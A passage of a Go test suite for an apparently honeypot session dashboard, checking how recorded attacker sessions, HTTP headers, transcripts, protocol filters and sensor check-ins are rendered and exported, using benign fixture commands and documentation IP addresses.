		t.Errorf("unexpected .cast dump: status=%d body=%s", recCast.Code, recCast.Body.String())
	}

	// Visiting absorbed legacy child ID redirects to canonical supersession URL.
	legacyID := store.MakeSessionID("s-ubu", "ss-2")
	recRedir := httptest.NewRecorder()
	h.ServeHTTP(recRedir, httptest.NewRequest(http.MethodGet, "/s/"+legacyID, http.NoBody))
	if recRedir.Code != http.StatusMovedPermanently || recRedir.Header().Get("Location") != "/s/"+id1 {
		t.Fatalf("expected 301 redirect to /s/%s, got %d location=%q", id1, recRedir.Code, recRedir.Header().Get("Location"))
	}
}

func TestOverlappingTelnetTranscriptKeepsConnectionNumbers(t *testing.T) {
	st, err := store.Open(t.Context(), "")
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close() //nolint:errcheck // in-memory store
	now := time.Now().UTC().Truncate(time.Second)
	var id string
	for i, timing := range []struct{ start, finish int }{{0, 107}, {14, 106}, {51, 65}} {
		start := now.Add(time.Duration(timing.start) * time.Second)
		end := now.Add(time.Duration(timing.finish) * time.Second)
		gotID, _, err := st.IngestSession(t.Context(), &ingest.SessionBundle{
			Sensor: "test-haiku", SID: fmt.Sprintf("telnet-%d", i+1),
			Env: "haiku", User: "root", AuthMethod: "telnet", RemoteIP: "192.0.2.44",
			StartTime: start, EndTime: end,
			Events: []ingest.Event{
				{TS: start, Kind: "login", Output: "Welcome\n"},
				{TS: end, Kind: "cmd", Input: "whoami", Output: "root\n"},
			},
		})
		if err != nil {
			t.Fatal(err)
		}
		if i == 0 {
			id = gotID
		} else if gotID != id {
			t.Fatalf("connection %d stored separately as %s", i+1, gotID)
		}
	}
	srv, err := New(Config{Store: st})
	if err != nil {
		t.Fatal(err)
	}
	for _, ext := range []string{"", ".txt", ".cast"} {
		rec := httptest.NewRecorder()
		srv.Handler().ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/s/"+id+ext, http.NoBody))
		if rec.Code != http.StatusOK {
			t.Fatalf("GET %q status = %d", ext, rec.Code)
		}
		body := rec.Body.String()
		for _, want := range []string{"connection #1", "connection #2", "connection #3", "connection #2 continued", "connection #1 continued"} {
			_, body, _ = strings.Cut(body, want)
			if body == "" {
				t.Fatalf("%q missing ordered marker %q", ext, want)
			}
		}
		for _, unwanted := range []string{"reconnect #", "connection #4", "connection #5"} {
			if strings.Contains(rec.Body.String(), unwanted) {
				t.Errorf("%q contains spurious marker %q", ext, unwanted)
			}
		}
	}
}

func TestHTTPAuditLabelsBodyByteCounts(t *testing.T) {
	st, err := store.Open(t.Context(), "")
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close() //nolint:errcheck // in-memory store
	now := time.Now().UTC()
	id, _, err := st.IngestSession(t.Context(), &ingest.SessionBundle{
		Sensor: "test-http", SID: "empty-response", AuthMethod: "http/request-evidence",
		StartTime: now, EndTime: now.Add(25 * time.Second), RXBytes: 17, LLMCalls: 2,
		Events: []ingest.Event{
			{TS: now, Kind: "http", Input: "POST /form"},
			{TS: now.Add(25 * time.Second), Kind: "cmd", Input: "printf example", Output: "timed out", ExitCode: 124},
			{TS: now.Add(25 * time.Second), Kind: "http-response", Output: "status=500 body_bytes=0"},
		},
		LLMFallbacks: []ingest.LLMFallback{
			{TS: now, Path: "/usr/bin/false", ExitCode: 1},
			{TS: now.Add(25 * time.Second), Path: "/usr/bin/printf", Error: "context deadline exceeded"},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	srv, err := New(Config{Store: st})
	if err != nil {
		t.Fatal(err)
	}
	handler := srv.Handler()
	audit := fetchJSON[store.SessionAuditReport](t, handler, "/s/"+id+".json", nil)
	if got := audit.Session; got.ByteCountBasis != "http_body" || got.RXBytes != 17 || got.TXBytes != 0 {
		t.Errorf("HTTP byte counters = %+v", got)
	}
	rec := httptest.NewRecorder()
	handler.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/s/"+id, http.NoBody))
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "request body ") ||
		!strings.Contains(rec.Body.String(), "response body ") {
		t.Errorf("HTTP body labels missing in session page, status %d", rec.Code)
	}
	for _, want := range []string{"[exit 124]", "HTTP 500", "after 25s"} {
		if !strings.Contains(rec.Body.String(), want) {
			t.Errorf("session page missing %q", want)
		}
	}
}

func TestHTTPReadSessionCountsRequestsSeparately(t *testing.T) {
	st, err := store.Open(t.Context(), "")
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close() //nolint:errcheck // in-memory store
	var id string
	now := time.Now().UTC()
	for i, sid := range []string{"read-first", "read-second"} {
		at := now.Add(time.Duration(i) * time.Second)
		gotID, _, err := st.IngestSession(t.Context(), &ingest.SessionBundle{
			Sensor: "test-http", SID: sid, AuthMethod: "http/request-evidence", RemoteIP: "192.0.2.20",
			StartTime: at, EndTime: at,
			Events: []ingest.Event{
				{TS: at, Kind: "http", Input: "GET /reports"},
				{TS: at, Kind: "http-response", Output: "status=200 body_bytes=32"},
			},
		})
		if err != nil {
			t.Fatal(err)
		}
		if i == 0 {
			id = gotID
		} else if gotID != id {
			t.Fatalf("second request stored in %q, want merged session %q", gotID, id)
		}
	}
	srv, err := New(Config{Store: st})
	if err != nil {
		t.Fatal(err)
	}
	handler := srv.Handler()
	base := "/s/" + id
	for _, target := range []string{base + ".json", "/api/v1/audit/sessions/" + id} {
		audit := fetchJSON[store.SessionAuditReport](t, handler, target, nil)
		if got := audit.Session.RequestCount; got == nil || *got != 2 {
			t.Errorf("GET %s did not report two requests", target)
		}
		if got := audit.Session; got.CommandCount != 0 || got.CommandEventCount != 0 {
			t.Errorf("GET %s reported %d commands and %d command events, want zero", target, got.CommandCount, got.CommandEventCount)
		}
	}
	for _, tc := range []struct{ target, want string }{
		{base + ".txt", "2 requests | 0 shell cmds"},
		{base + "/card.svg", "2 request(s), 0 shell cmd(s)"},
		{"/sessions", `<td class="num">2 requests</td>`},
	} {
		rec := httptest.NewRecorder()
		handler.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, tc.target, http.NoBody))
		if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), tc.want) {
			t.Errorf("GET %s returned %d, want 200 and %q", tc.target, rec.Code, tc.want)
		}
	}
}

func TestHTTPTranscriptLabelsRequests(t *testing.T) {
	sess := &store.Session{
		AuthMethod: "http/request-evidence",
		Logins:     []store.SessionLogin{{SID: "first"}, {SID: "second"}},
		Events: []ingest.Event{
			{Kind: "http", LoginSID: "first"},
			{Kind: "http", LoginSID: "second"},
			{Kind: "http-response", LoginSID: "first"},
			{Kind: "http-response", LoginSID: "second"},
		},
	}
	want := []string{"request #1", "request #2", "request #1 continued", "request #2 continued"}
	for i, got := range transcriptConnectionLabels(sess) {
		if got != want[i] {
			t.Errorf("label %d = %q, want %q", i, got, want[i])
		}
	}
}

func TestLocalTimeMarkup(t *testing.T) {
	ts := time.Date(2026, 12, 5, 15, 4, 5, 0, time.UTC)
	got := string(formatLocalTimeHTML(ts, "datetime-tz"))
	want := `<time datetime="2026-12-05T15:04:05Z" data-fmt="datetime-tz" title="2026-12-05 15:04:05 UTC">2026-12-05 15:04:05 UTC</time>`
	if got != want {
		t.Fatalf("formatLocalTimeHTML = %q, want %q", got, want)
	}
	if empty := formatLocalTimeHTML(time.Time{}, "datetime"); empty != "" {
		t.Fatalf("expected empty HTML for zero time, got %q", empty)
	}

	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Logf("close store: %v", err)
		}
	})

	id, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "s-tz",
		SID:           "tz-1",
		Env:           "openwrt",
		Hostname:      "OpenWrt",
		OS:            "OpenWrt 24.10.1 mipsel",
		Arch:          "mips",
		User:          "root",
		AuthMethod:    "telnet",
		Password:      "admin",
		ClientVersion: "telnet",
		RemoteAddr:    "203.0.113.99:40001",
		RemoteIP:      "203.0.113.99",
		StartTime:     ts,
		EndTime:       ts.Add(2 * time.Second),
		Events: []ingest.Event{
			{TS: ts.Add(time.Second), Kind: "cmd", Input: "id", Output: "uid=0(root)\n"},
		},
	})
	if err != nil {
		t.Fatalf("ingest session: %v", err)
	}

	srv, err := New(Config{Store: st})
	if err != nil {
		t.Fatalf("new server: %v", err)
	}
	h := srv.Handler()

	for _, tc := range []struct {
		path string
		want []string
	}{
		{"/", []string{`datetime="2026-12-05T15:04:05Z"`, `data-fmt="ago"`}},
		{"/s/" + id, []string{`title="15:04:06 UTC"`}},
		{"/sessions", []string{`<span class="tz-label">UTC</span>`, `data-fmt="datetime"`}},
		{"/hosts", []string{`data-fmt="ago"`}},
		{"/live", []string{`<span class="tz-label">UTC</span>`}},
		{"/static/app.js", []string{`formatLocalTime`, `localTZLabel`, `localizeLiveLine`}},
	} {
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, tc.path, http.NoBody))
		if rec.Code != http.StatusOK {
			t.Fatalf("GET %s => %d", tc.path, rec.Code)
		}
		body := rec.Body.String()
		for _, needle := range tc.want {
			if !strings.Contains(body, needle) {
				t.Errorf("GET %s missing %q", tc.path, needle)
			}
		}
	}
}

func TestWebShellWindowSpansEntireSession(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close() //nolint:errcheck // in-memory store

	start := time.Date(2026, 12, 22, 18, 44, 14, 0, time.UTC)
	const requests = maxTranscriptEvents/2 + 20
	bundle := &ingest.SessionBundle{
		Sensor: "test-web", SID: "full-browser", AuthMethod: "https/nextjs-action",
		Env: "haiku", OS: "Haiku R1/beta5", User: "guest", Hostname: "example", RemoteIP: "192.0.2.1",
		StartTime: start, EndTime: start.Add(requests * time.Second),
	}
	for i := range requests {
		ts := start.Add(time.Duration(i) * time.Second)
		bundle.Events = append(bundle.Events, ingest.Event{TS: ts, Kind: "http", Input: fmt.Sprintf("GET /item/%04d", i)})
		if i == requests/2 {
			bundle.Events = append(bundle.Events, ingest.Event{TS: ts, Kind: "cmd", Input: "echo middle", Output: "middle output"})
		}
		bundle.Events = append(bundle.Events, ingest.Event{TS: ts.Add(time.Millisecond), Kind: "http-response", Output: "status=200 body_bytes=0"})
	}
	id, _, err := st.IngestSession(ctx, bundle)
	if err != nil {
		t.Fatal(err)
	}
	srv, err := New(Config{Store: st})
	if err != nil {
		t.Fatal(err)
	}
	rec := httptest.NewRecorder()
	srv.Handler().ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/s/"+id, http.NoBody))
	body := rec.Body.String()
	const frame = `class="navigator" data-browser="haiku" aria-label="Recorded web shell in WebPositive"`
	if rec.Code != http.StatusOK || strings.Count(body, frame) != 1 || strings.Contains(body, "events omitted") {
		t.Fatalf("expected a single complete browser window, status %d", rec.Code)
	}
	_, content, _ := strings.Cut(body, `class="nav-document"`)
	content, _, found := strings.Cut(content, `class="nav-status"`)
	if !found || strings.Count(content, `<article class="http-exchange`) != requests {
		t.Fatalf("expected %d exchanges before the browser status bar", requests)
	}
	for _, marker := range []string{"/item/0000", "middle output", fmt.Sprintf("/item/%04d", requests-1)} {
		_, content, found = strings.Cut(content, marker)
		if !found {
			t.Fatalf("missing or out of order in the browser window: %q", marker)
		}
	}
}

func TestSessionHTTPHeadersDisplay(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	ts := time.Date(2026, 12, 5, 16, 0, 0, 0, time.UTC)
	id, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "s-web",
		SID:           "http-abcdef123456",
		ConnectionID:  "http-abcdef123456",
		Env:           "ubuntu-amd64",
		Hostname:      "ml-node-01",
		OS:            "Ubuntu 24.04.5 LTS x86_64",
		Arch:          "x86_64",
		User:          "www-data",
		AuthMethod:    "http/nextjs-action",
		ClientVersion: "CustomProbe/9.1",
		RemoteAddr:    "198.51.100.55:42000",
		RemoteIP:      "198.51.100.55",
		LocalAddr:     "10.0.0.1:80",
		LoginCommand:  "POST /",
		StartTime:     ts,
		EndTime:       ts.Add(time.Second),
		Events: []ingest.Event{
			{TS: ts, Kind: "http", Input: "POST /", Output: "POST / HTTP/1.1\nHost: ml-node-01\nNext-Action: act-42\nX-Forwarded-For: 10.9.8.7\n"},
			{TS: ts, Kind: "http-response", Output: "status=500 body_bytes=4 streamed=false\nContent-Type: text/x-component\nbody=\"test\""},
		},
		SSHRequests: []ingest.SSHRequest{
			{TS: ts, Type: "http-header", Value: "Host: ml-node-01"},
			{TS: ts, Type: "http-header", Value: "Next-Action: act-42"},
			{TS: ts, Type: "http-header", Value: "X-Forwarded-For: 10.9.8.7"},
			{TS: ts, Type: "http-header", Value: "accept-language: fr-CA, fr;q=0.9"},
			{TS: ts, Type: "http-header", Value: "X-Time-Zone: America/Toronto"},
		},
	})
	if err != nil {
		t.Fatalf("ingest session: %v", err)
	}

	srv, err := New(Config{Store: st, PublicURL: "https://bots.atomdrift.org"})
	if err != nil {
		t.Fatalf("new server: %v", err)
	}
	h := srv.Handler()

	// HTML dashboard renders Client HTTP Headers without duplicating them into SSH Channel Requests.
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/s/"+id, http.NoBody))
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /s/%s => %d", id, rec.Code)
	}
	body := rec.Body.String()
	for _, want := range []string{
		`href="https://www.virustotal.com/gui/ip-address/198.51.100.55"`,
		"<dt>User-agent:</dt>",
		"CustomProbe/9.1",
		`<dt>Target:</dt><dd><a href="/host/ml-node-01/ubuntu-amd64">ml-node-01</a> (Ubuntu 24.04.5 LTS / x86_64)</dd>`,
		"<dt>Protocol:</dt><dd>80/tcp (http)</dd>",
		"<dd>fr-CA, fr;q=0.9</dd>",
		`<time datetime="2026-12-05T11:00:00-05:00">2026-12-05 11:00:00 EST</time>`,
		"<span class=\"http-method\">POST</span> <code>/</code>",
		"HTTP 500",
		"5 HTTP headers",
		"<h4>Client HTTP Headers</h4>",
		"<code>Next-Action</code>",
		"<code>act-42</code>",
		"<code>X-Forwarded-For</code>",
		"<code>10.9.8.7</code>",
	} {
		if !strings.Contains(body, want) {
			t.Errorf("GET /s/%s missing %q", id, want)
		}
	}
	for _, unwanted := range []string{"No shell commands were recorded.", "No CVE attributed", "<h2>REQUESTS</h2>", "0 shell cmds"} {
		if strings.Contains(body, unwanted) {
			t.Errorf("GET /s/%s unexpectedly contained %q", id, unwanted)
		}
	}
	if strings.Contains(body, "curl -X POST") {
		t.Errorf("GET /s/%s reconstructed the request as curl", id)
	}
	if strings.Contains(body, "<h4>SSH Channel Requests</h4>") {
		t.Errorf("GET /s/%s unexpectedly showed SSH Channel Requests for HTTP-only headers", id)
	}

	// Raw .txt export renders the HTTP request as a curl invocation from the client prompt.
	trec := httptest.NewRecorder()
	h.ServeHTTP(trec, httptest.NewRequest(http.MethodGet, "/s/"+id+".txt", http.NoBody))
	if trec.Code != http.StatusOK {
		t.Fatalf("GET /s/%s.txt => %d", id, trec.Code)
	}
	txtBody := trec.Body.String()
	wantCurl := "client@198.51.100.55:~$ curl -X POST 'http://ml-node-01/' \\\n" +
		"  -H 'Next-Action: act-42' \\\n" +
		"  -H 'X-Forwarded-For: 10.9.8.7'\n"
	if !strings.Contains(txtBody, wantCurl) {
		t.Errorf("GET /s/%s.txt missing curl request:\ngot:\n%s\nwant substring:\n%s", id, txtBody, wantCurl)
	}

	// JSON session export exposes structured http_headers.
	jrec := httptest.NewRecorder()
	h.ServeHTTP(jrec, httptest.NewRequest(http.MethodGet, "/s/"+id+".json", http.NoBody))
	if jrec.Code != http.StatusOK {
		t.Fatalf("GET /s/%s.json => %d", id, jrec.Code)
	}
	var rep store.SessionAuditReport
	if err := json.Unmarshal(jrec.Body.Bytes(), &rep); err != nil {
		t.Fatalf("unmarshal session json: %v", err)
	}
	if len(rep.HTTPHeaders) != 5 || rep.HTTPHeaders[1].Name != "Next-Action" || rep.HTTPHeaders[1].Value != "act-42" {
		t.Errorf("http_headers = %+v", rep.HTTPHeaders)
	}
	if len(rep.SSHRequests) != 0 {
		t.Errorf("ssh_requests = %+v, want empty", rep.SSHRequests)
	}
	if len(rep.Events) != 2 || rep.Events[1].Kind != "http-response" ||
		!strings.Contains(rep.Events[1].Output, "status=500") || rep.Events[1].LoginSID != "http-abcdef123456" {
		t.Errorf("events = %+v, want response attached to its request login", rep.Events)
	}
}

func TestProtocolFilter(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	ts := time.Date(2026, 12, 5, 17, 0, 0, 0, time.UTC)
	seed := []struct {
		sid, method, ip string
	}{
		{"s-ssh-1", "password", "198.51.100.1"},
		{"s-telnet-1", "telnet", "198.51.100.2"},
		{"s-http-1", "http/netlink-gpon-rce", "198.51.100.3"},
		{"s-https-1", "https/metabase-validate", "198.51.100.4"},
		{"s-pg-1", "pgsql/password", "198.51.100.5"},
		{"s-docker-1", "docker/api", "198.51.100.6"},
		{"s-docker-2", "http/docker-exec", "198.51.100.7"},
	}
	for i, s := range seed {
		_, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
			Sensor:     "s-proto",
			SID:        s.sid,
			Env:        "ubuntu-amd64",
			Hostname:   "ml-node-01",
			OS:         "Ubuntu 24.04.5 LTS",
			Arch:       "x86_64",
			User:       "root",
			AuthMethod: s.method,
			RemoteAddr: s.ip + ":40000",
			RemoteIP:   s.ip,
			StartTime:  ts.Add(time.Duration(i) * time.Minute),
			EndTime:    ts.Add(time.Duration(i)*time.Minute + time.Second),
			Events: []ingest.Event{
				{TS: ts.Add(time.Duration(i) * time.Minute), Kind: "cmd", Input: "id", Output: "uid=0(root)\n"},
			},
		})
		if err != nil {
			t.Fatalf("ingest %s: %v", s.sid, err)
		}
	}

	srv, err := New(Config{Store: st})
	if err != nil {
		t.Fatalf("new server: %v", err)
	}
	h := srv.Handler()

	cases := []struct {
		proto   string
		wantIPs []string
		hideIPs []string
	}{
		{"ssh", []string{"198.51.100.1"}, []string{"198.51.100.2", "198.51.100.3", "198.51.100.4", "198.51.100.5", "198.51.100.6", "198.51.100.7"}},
		{"telnet", []string{"198.51.100.2"}, []string{"198.51.100.1", "198.51.100.3", "198.51.100.4", "198.51.100.5", "198.51.100.6", "198.51.100.7"}},
		{"http", []string{"198.51.100.3"}, []string{"198.51.100.1", "198.51.100.2", "198.51.100.4", "198.51.100.5", "198.51.100.6", "198.51.100.7"}},
		{"https", []string{"198.51.100.4"}, []string{"198.51.100.1", "198.51.100.2", "198.51.100.3", "198.51.100.5", "198.51.100.6", "198.51.100.7"}},
		{"postgres", []string{"198.51.100.5"}, []string{"198.51.100.1", "198.51.100.2", "198.51.100.3", "198.51.100.4", "198.51.100.6", "198.51.100.7"}},
		{"docker", []string{"198.51.100.6", "198.51.100.7"}, []string{"198.51.100.1", "198.51.100.2", "198.51.100.3", "198.51.100.4", "198.51.100.5"}},
	}
	// The search page lists remote IPs; the front-page gallery only links to
	// transcripts, so match those by session ID instead.
	sidByIP := map[string]string{}
	for _, s := range seed {
		sidByIP[s.ip] = `href="/s/` + s.sid + `-`
	}
	for _, tc := range cases {
		for _, target := range []string{"/sessions?proto=" + tc.proto, "/?proto=" + tc.proto} {
			rec := httptest.NewRecorder()
			h.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, target, http.NoBody))
			if rec.Code != http.StatusOK {
				t.Fatalf("GET %s => %d", target, rec.Code)
			}
			body := rec.Body.String()
			needle := func(ip string) string {
				if strings.HasPrefix(target, "/?") {
					return sidByIP[ip]
				}
				return ip
			}
			for _, want := range tc.wantIPs {
				if !strings.Contains(body, needle(want)) {
					t.Errorf("GET %s missing session from %s", target, want)
				}
			}
			for _, bad := range tc.hideIPs {
				if strings.Contains(body, needle(bad)) {
					t.Errorf("GET %s unexpectedly included session from %s", target, bad)
				}
			}
		}
	}
}

func TestSessionEncounterTitleAndOtherSightings(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	ts := time.Date(2026, 12, 5, 16, 40, 0, 0, time.UTC)
	vaxID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor: "s1", SID: "vax-1", Env: "netbsd-vax", Hostname: "vaxstation-01",
		OS: "NetBSD 10.1/vax", Arch: "vax", User: "ubuntu", Password: "ubuntu",
		RemoteIP: "165.140.158.172", StartTime: ts, EndTime: ts.Add(2 * time.Second),
		Events: []ingest.Event{
			{TS: ts, Kind: "cmd", Input: "lspci | grep VGA", Output: "sh: lspci: not found\n", ExitCode: 127},
		},
	})
	if err != nil {
		t.Fatalf("ingest vax: %v", err)
	}
	winID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor: "s2", SID: "win-1", Env: "windows11", Hostname: "WORKSTATION-01",
		OS: "Microsoft Windows 11 Pro", Arch: "amd64", User: "deploy", Password: "deploy",
		RemoteIP: "165.140.158.172", StartTime: ts.Add(time.Minute), EndTime: ts.Add(time.Minute + 2*time.Second),
		Events: []ingest.Event{
			{TS: ts.Add(time.Minute), Kind: "cmd", Input: "lspci | grep VGA", Output: "'lspci' is not recognized\n", ExitCode: 1},
		},
	})
	if err != nil {
		t.Fatalf("ingest win: %v", err)
	}
	winSess, err := st.GetSession(ctx, winID)
	if err != nil {
		t.Fatalf("get win session: %v", err)
	}
	if err := st.SaveRoast(ctx, &store.Personality{
		Hash:  winSess.PersonalityHash,
		Name:  "The Unfortunate Tourist",
		Roast: "Sprays lspci everywhere.",
	}); err != nil {
		t.Fatalf("save species roast: %v", err)
	}
	if err := st.SaveEnvRoast(ctx, winSess.PersonalityHash, "windows11",
		"The Unfortunate Tourist meets an open PowerShell",
		"Tried piping lspci into grep inside Windows 11 PowerShell.",
	); err != nil {
		t.Fatalf("save env roast: %v", err)
	}

	srv, err := New(Config{Store: st, PublicURL: "https://bots.atomdrift.org"})
	if err != nil {
		t.Fatalf("new server: %v", err)
	}
	h := srv.Handler()

	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/s/"+winID, http.NoBody))
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /s/%s => %d", winID, rec.Code)
	}
	body := rec.Body.String()
	for _, want := range []string{
		"The Unfortunate Tourist meets an open PowerShell",
		"Tried piping lspci into grep inside Windows 11 PowerShell.",
		"<h2>OTHER OSES</h2>",
		"/s/" + vaxID,
		"vaxstation-01",
		"NetBSD 10.1/vax",
	} {
		if !strings.Contains(body, want) {
			t.Errorf("GET /s/%s missing %q", winID, want)
		}
	}

	txtRec := httptest.NewRecorder()
	h.ServeHTTP(txtRec, httptest.NewRequest(http.MethodGet, "/s/"+winID+".txt", http.NoBody))
	if !strings.Contains(txtRec.Body.String(), "| ENCOUNTER  The Unfortunate Tourist meets an open PowerShell") {
		t.Errorf("GET /s/%s.txt missing encounter title:\n%s", winID, txtRec.Body.String())
	}
}

func TestFrontPageMoreShowsThumbnails(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	ts := time.Date(2026, 12, 5, 18, 0, 0, 0, time.UTC)
	seed := []struct {
		sid, env, host, osName, arch, ip, cmd string
	}{
		{"fp-1", "arcaos", "warpgw01", "ArcaOS 5.1.2", "i386", "198.51.100.11", "ver"},
		{"fp-2", "inferno", "virgil", "Inferno Fourth Edition", "386", "198.51.100.12", "lc /dis"},
		{"fp-3", "solaris11", "sparky-t4", "Oracle Solaris 11.2", "sparc64", "198.51.100.13", "uname -a"},
	}
	for i, s := range seed {
		_, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
			Sensor:     "s-fp",
			SID:        s.sid,
			Env:        s.env,
			Hostname:   s.host,
			OS:         s.osName,
			Arch:       s.arch,
			User:       "root",
			Password:   "123456",
			AuthMethod: "password",
			RemoteIP:   s.ip,
			StartTime:  ts.Add(time.Duration(i) * time.Minute),
			EndTime:    ts.Add(time.Duration(i)*time.Minute + 2*time.Second),
			Events: []ingest.Event{
				{TS: ts.Add(time.Duration(i) * time.Minute), Kind: "cmd", Input: s.cmd, Output: "ok\n"},
			},
		})
		if err != nil {
			t.Fatalf("ingest %s: %v", s.sid, err)
		}
	}

	srv, err := New(Config{Store: st})
	if err != nil {
		t.Fatalf("new server: %v", err)
	}
	h := srv.Handler()

	// Page 1 (limit=2): shows gallery thumbnails and "more ->" pointing to front-page offset, not /sessions.
	w1 := httptest.NewRecorder()
	h.ServeHTTP(w1, httptest.NewRequest(http.MethodGet, "/?view=latest&proto=ssh&limit=2", http.NoBody))
	if w1.Code != http.StatusOK {
		t.Fatalf("GET page 1 => %d", w1.Code)
	}
	b1 := w1.Body.String()
	for _, want := range []string{
		`class="gallery"`,
		`class="term term-inferno"`,
		`data-os-term="inferno"`,
		`more &rarr;`,
		`offset=2`,
		`proto=ssh`,
		`view=latest`,
	} {
		if !strings.Contains(b1, want) {
			t.Errorf("page 1 missing %q", want)
		}
	}
	if strings.Contains(b1, `href="/sessions?interesting=1`) {
		t.Errorf("page 1 more button still links to /sessions table view")
	}

	// Page 2 (offset=2, limit=2): shows remaining ArcaOS thumbnail card in gallery style with prev pager link.
	w2 := httptest.NewRecorder()
	h.ServeHTTP(w2, httptest.NewRequest(http.MethodGet, "/?view=latest&proto=ssh&limit=2&offset=2", http.NoBody))
	if w2.Code != http.StatusOK {
		t.Fatalf("GET page 2 => %d", w2.Code)
	}
	b2 := w2.Body.String()
	for _, want := range []string{
		`class="gallery"`,
		`class="term term-os2"`,
		`data-os-term="os2"`,
		`Ctrl&#43;Esc = Window List`,
		`Type HELP = help`,
		`page 2`,
		`&larr; prev`,
	} {
		if !strings.Contains(b2, want) {
			t.Errorf("page 2 missing %q", want)
		}
	}
	if strings.Contains(b2, `<table class="rows">`) {
		t.Errorf("page 2 unexpectedly rendered table view instead of thumbnail gallery")
	}
	if strings.Contains(b2, `offset=4`) {
		t.Errorf("page 2 unexpectedly rendered next link past end of results")
	}

	// Default page (limit=12 >= 3 sessions): no dead "more ->" link.
	wAll := httptest.NewRecorder()
	h.ServeHTTP(wAll, httptest.NewRequest(http.MethodGet, "/", http.NoBody))
	if wAll.Code != http.StatusOK {
		t.Fatalf("GET / => %d", wAll.Code)
	}
	if strings.Contains(wAll.Body.String(), `more &rarr;`) {
		t.Errorf("GET / showed dead more link when all sessions fit on page 1")
	}
}

func TestHostsOnlineCheckinsAndConnectButtons(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	// Seed an offline host so we can verify both online and offline rendering + ?online=1 filter.
	oldTS := time.Now().UTC().Add(-2 * time.Hour)
	if _, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor: "sensor-offline", SID: "off-1", Env: "haiku", Hostname: "shredder",
		OS: "Haiku R1/beta5", Arch: "x86_64", User: "user", RemoteIP: "203.0.113.5",
		LocalAddr: "10.0.0.5:22", StartTime: oldTS, EndTime: oldTS.Add(time.Second),
	}); err != nil {
		t.Fatalf("ingest offline session: %v", err)
	}

	srv, err := New(Config{
		Store:  st,
		Tokens: map[string]string{"tok-live": "sensor-live", "tok-v6": "sensor-v6"},
	})
	if err != nil {
		t.Fatalf("new server: %v", err)
	}
	h := srv.Handler()

	// Unauthenticated checkin must be rejected.
	reqUnauth := httptest.NewRequest(http.MethodPost, "/api/v1/ingest/checkin", strings.NewReader(`{"env":"ultrix","hostname":"ds5000-01"}`))
	wUnauth := httptest.NewRecorder()
	h.ServeHTTP(wUnauth, reqUnauth)
	if wUnauth.Code != http.StatusUnauthorized {
		t.Fatalf("unauth checkin status = %d, want 401", wUnauth.Code)
	}

	// Authenticated checkin behind loopback reverse proxy infers IP from X-Forwarded-For.
	postCheckin := func(tok string, payload ingest.Checkin, remoteAddr, xff string) {
		t.Helper()
		raw, mErr := json.Marshal(payload)
		if mErr != nil {
			t.Fatalf("marshal checkin: %v", mErr)
		}
		var gz bytes.Buffer
		gzw := gzip.NewWriter(&gz)
		if _, wErr := gzw.Write(raw); wErr != nil {
			t.Fatalf("gzip checkin: %v", wErr)
		}
		if cErr := gzw.Close(); cErr != nil {
			t.Fatalf("close gzip: %v", cErr)
		}
		req := httptest.NewRequest(http.MethodPost, "/api/v1/ingest/checkin", &gz)
		req.RemoteAddr = remoteAddr
		req.Header.Set("Authorization", "Bearer "+tok)
		req.Header.Set("Content-Encoding", "gzip")
		if xff != "" {
			req.Header.Set("X-Forwarded-For", xff)
		}
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		if rec.Code != http.StatusAccepted {
			t.Fatalf("POST checkin => %d: %s", rec.Code, rec.Body.String())
		}
	}

	postCheckin("tok-live", ingest.Checkin{
		Env:        "ultrix",
		Hostname:   "ds5000-01",
		OS:         "DEC ULTRIX V4.5",
		Arch:       "mips",
		SSHPort:    22,
		TelnetPort: 23,
	}, "127.0.0.1:45678", "198.51.100.44, 10.0.0.1")

	postCheckin("tok-v6", ingest.Checkin{
		Env:        "arcaos",
